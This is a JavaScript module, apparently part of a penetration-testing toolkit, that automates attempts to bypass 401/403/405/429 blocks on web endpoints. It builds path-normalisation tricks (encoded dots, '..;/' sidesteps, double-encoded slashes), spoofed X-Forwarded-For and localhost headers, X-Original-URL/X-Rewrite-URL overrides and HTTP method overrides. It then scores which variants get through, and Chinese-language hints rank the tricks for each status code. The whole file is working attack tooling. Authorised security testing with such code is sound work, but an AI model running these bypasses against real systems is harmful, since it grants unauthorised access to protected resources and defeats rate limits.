// Gateway / status-code bypass engine (pt_bypass).
//
// A protected endpoint answers 401/403/405/429; the question is whether the block
// is enforced by the application, or by a gateway that can be confused. This
// module sends a curated set of variants that real gateways (nginx ingress, Envoy,
// Spring Security path matchers, Cloudflare rules, WAF pre-handlers) disagree on:
//
//   path      trailing slash, //, /./, %2e, matrix params (;), .json, uppercase,
//             encoded slash, backslash …
//   header    X-Forwarded-For / X-Real-IP / X-Originating-IP / X-Forwarded-Host /
//             Forwarded: …  (client-IP trust and host-based routing)
//   override  X-Original-URL / X-Rewrite-URL against a decoy path (path-based ACLs)
//   method    alternate HTTP methods, X-HTTP-Method-Override / X-Method-Override
//
// Raw paths are sent with node:http(s) request so the URL parser does not
// normalize `/./admin` or `%2e` back to `/admin` before it leaves the process.
import http from 'node:http'
import https from 'node:https'
import { textSimilarity, snippet } from './http.js'

export const BYPASS_GROUPS = ['path', 'header', 'override', 'method']

const GROUP_CLASS = {
  path: 'forced-browsing',
  header: 'auth-bypass',
  override: 'method-tampering',
  method: 'method-tampering',
}

/** 用原始 path 发请求（绕过 URL 规范化）。 */
function sendRaw({ url, rawPath, method, headers = {}, body, timeoutMs = 9000 }) {
  return new Promise((resolve) => {
    let base
    try {
      base = new URL(url)
    } catch (error) {
      resolve({ status: 0, ms: 0, headers: {}, body: '', bytes: 0, error: `bad url: ${error.message}` })
      return
    }
    const isHttps = base.protocol === 'https:'
    const lib = isHttps ? https : http
    const started = performance.now()
    const outHeaders = { 'user-agent': 'artex-ops-probe/1.0', ...headers }
    let payload
    if (body !== undefined && body !== null) {
      payload = typeof body === 'string' ? body : JSON.stringify(body)
      if (!Object.keys(outHeaders).some((key) => key.toLowerCase() === 'content-type')) outHeaders['content-type'] = 'application/json'
      outHeaders['content-length'] = Buffer.byteLength(payload)
    }
    const req = lib.request(
      {
        hostname: base.hostname,
        port: base.port || (isHttps ? 443 : 80),
        path: rawPath,
        method: String(method ?? 'GET').toUpperCase(),
        headers: outHeaders,
        rejectUnauthorized: false,
        timeout: timeoutMs,
      },
      (res) => {
        const chunks = []
        res.on('data', (chunk) => chunks.push(chunk))
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8')
          resolve({
            status: res.statusCode ?? 0,
            ms: Math.round(performance.now() - started),
            headers: res.headers,
            body: text.length > 60000 ? `${text.slice(0, 60000)}…` : text,
            bytes: text.length,
            error: '',
          })
        })
      },
    )
    req.on('timeout', () => {
      req.destroy(new Error('timeout'))
    })
    req.on('error', (error) => {
      resolve({ status: 0, ms: Math.round(performance.now() - started), headers: {}, body: '', bytes: 0, error: error.message })
    })
    if (payload !== undefined) req.write(payload)
    req.end()
  })
}

export function buildBypassVariants({ url, method = 'GET', headers = {}, body } = {}) {
  const base = new URL(url)
  const path = base.pathname || '/'
  const query = base.search || ''
  const origin = base.origin
  const lastSegment = path.split('/').filter(Boolean).pop() ?? ''
  const variants = []
  const addPath = (label, rawPath, extraHeaders = {}) =>
    variants.push({ group: 'path', label, url, rawPath: rawPath + query, method, headers: { ...headers, ...extraHeaders }, body })
  const addHeader = (label, extraHeaders) =>
    variants.push({ group: 'header', label, url, rawPath: path + query, method, headers: { ...headers, ...extraHeaders }, body })
  const addOverride = (label, extraHeaders, rawPath = '/') =>
    variants.push({ group: 'override', label, url: origin, rawPath, method, headers: { ...headers, ...extraHeaders }, body })
  const addMethod = (label, nextMethod, extraHeaders = {}) =>
    variants.push({ group: 'method', label, url, rawPath: path + query, method: nextMethod, headers: { ...headers, ...extraHeaders }, body })

  // ── path tricks ────────────────────────────────────────────────────────────
  addPath('trailing-slash', `${path}/`)
  addPath('double-slash', `//${path.replace(/^\//, '')}`)
  addPath('dot-prefix', `/.${path}`)
  addPath('dot-suffix', `${path}/.`)
  addPath('encoded-dot-prefix', `/%2e${path}`)
  addPath('matrix-semicolon', `${path};`)
  addPath('matrix-ext', `${path};.json`)
  addPath('json-extension', `${path}.json`)
  addPath('uppercase', path.toUpperCase())
  addPath('trailing-space', `${path}%20`)
  addPath('encoded-slash-suffix', `${path}%2f`)
  addPath('double-encoded-slash', `/${path.replace(/^\//, '').replace(/\//g, '%252f')}`)
  addPath('dotdot-sidestep', `${path}/..;/${lastSegment}`)
  addPath('backslash', path.replace(/\//g, '\\'))

  // ── client-IP / host-routing headers ───────────────────────────────────────
  addHeader('x-forwarded-for', { 'X-Forwarded-For': '127.0.0.1' })
  addHeader('x-real-ip', { 'X-Real-IP': '127.0.0.1' })
  addHeader('x-originating-ip', { 'X-Originating-IP': '127.0.0.1' })
  addHeader('x-client-ip', { 'X-Client-IP': '127.0.0.1' })
  addHeader('x-remote-ip', { 'X-Remote-IP': '127.0.0.1' })
  addHeader('x-remote-addr', { 'X-Remote-Addr': '127.0.0.1' })
  addHeader('x-custom-ip-authorization', { 'X-Custom-IP-Authorization': '127.0.0.1' })
  addHeader('x-forwarded-host', { 'X-Forwarded-Host': 'localhost' })
  addHeader('x-host', { 'X-Host': 'localhost' })
  addHeader('x-forwarded-server', { 'X-Forwarded-Server': 'localhost' })
  addHeader('x-forwarded-proto', { 'X-Forwarded-Proto': 'https' })
  addHeader('forwarded', { Forwarded: 'for=127.0.0.1;host=localhost;proto=https' })
  addHeader('referer', { Referer: origin + path })

  // ── path-override headers ──────────────────────────────────────────────────
  addOverride('x-original-url', { 'X-Original-URL': path })
  addOverride('x-rewrite-url', { 'X-Rewrite-URL': path })
  addOverride('x-original-uri', { 'X-Original-URI': path })
  addOverride('x-forwarded-prefix', { 'X-Forwarded-Prefix': path })

  // ── methods ────────────────────────────────────────────────────────────────
  for (const nextMethod of ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS']) {
    if (nextMethod === String(method).toUpperCase()) continue
    addMethod(`method-${nextMethod.toLowerCase()}`, nextMethod)
  }
  addMethod('http-method-override-get', method, { 'X-HTTP-Method-Override': 'GET' })
  addMethod('http-method-override-post', method, { 'X-HTTP-Method-Override': 'POST' })
  addMethod('x-method-override-get', method, { 'X-Method-Override': 'GET' })

  return variants
}

function statusHint(status) {
  if (status === 401) return '401 常见于鉴权中间件：先试 X-Forwarded-* / X-Original-URL / 路径变体，再看是否只在网关层拦截'
  if (status === 403) return '403 可能是路径 ACL 或 WAF：优先 path 组与 X-Original-URL / X-Rewrite-URL'
  if (status === 405) return '405 是方法不允许：优先 method 组与 X-HTTP-Method-Override'
  if (status === 429) return '429 是限速：X-Forwarded-For 轮换可能被当作不同客户端'
  return `基线 ${status}：按路径/头/方法三组逐一试探，命中即说明拦截层与业务层判断不一致`
}

export async function runBypass({
  url,
  method = 'GET',
  headers = {},
  body,
  timeoutMs = 9000,
  groups = null,
  blockedStatuses = [401, 403, 405, 429],
} = {}) {
  const base = new URL(url)
  const rawPath = (base.pathname || '/') + (base.search || '')
  const baseline = await sendRaw({ url, rawPath, method, headers, body, timeoutMs })
  const allowedGroups = Array.isArray(groups) && groups.length > 0 ? groups : BYPASS_GROUPS
  if (baseline.status >= 200 && baseline.status < 400) {
    return {
      skipped: true,
      reason: `基线返回 ${baseline.status}（未被拦），没有可绕的拦截层`,
      baseline: { status: baseline.status, ms: baseline.ms, bytes: baseline.bytes, snippet: snippet(baseline.body, 200) },
      variants: [],
      hits: [],
    }
  }
  const variants = buildBypassVariants({ url, method, headers, body }).filter((item) => allowedGroups.includes(item.group))
  const results = []
  const hits = []
  for (const variant of variants) {
    const response = await sendRaw({
      url: variant.url,
      rawPath: variant.rawPath,
      method: variant.method,
      headers: variant.headers,
      body: variant.body,
      timeoutMs,
    })
    const similarity = Math.round(textSimilarity(baseline.body, response.body) * 100) / 100
    const item = {
      group: variant.group,
      label: variant.label,
      method: variant.method,
      rawPath: variant.rawPath,
      addedHeaders: Object.fromEntries(
        Object.entries(variant.headers ?? {}).filter(([key]) => !(key in headers)),
      ),
      status: response.status,
      ms: response.ms,
      bytes: response.bytes,
      similarity,
      snippet: snippet(response.body, 200),
    }
    results.push(item)
    const isOpen = response.status >= 200 && response.status < 400 && !(response.status === baseline.status)
    const bodyDiff = response.status === baseline.status && similarity < 0.4 && response.bytes > baseline.bytes * 1.5 && response.bytes > 0
    if (isOpen || bodyDiff) {
      hits.push({
        ...item,
        criterion: isOpen ? 'status-open' : 'body-diff',
        classId: GROUP_CLASS[variant.group] ?? 'auth-bypass',
        baselineStatus: baseline.status,
        detail: isOpen
          ? `${baseline.status} → ${response.status}（${variant.group}:${variant.label}）`
          : `${baseline.status} 但响应体差异大（sim ${similarity}，${baseline.bytes}B → ${response.bytes}B）`,
        evidenceSnippet: snippet(response.body, 300),
      })
    }
  }
  return {
    skipped: false,
    hint: statusHint(baseline.status),
    blockedStatuses,
    baseline: { status: baseline.status, ms: baseline.ms, bytes: baseline.bytes, snippet: snippet(baseline.body, 200) },
    variants: results,
    hits,
  }
}
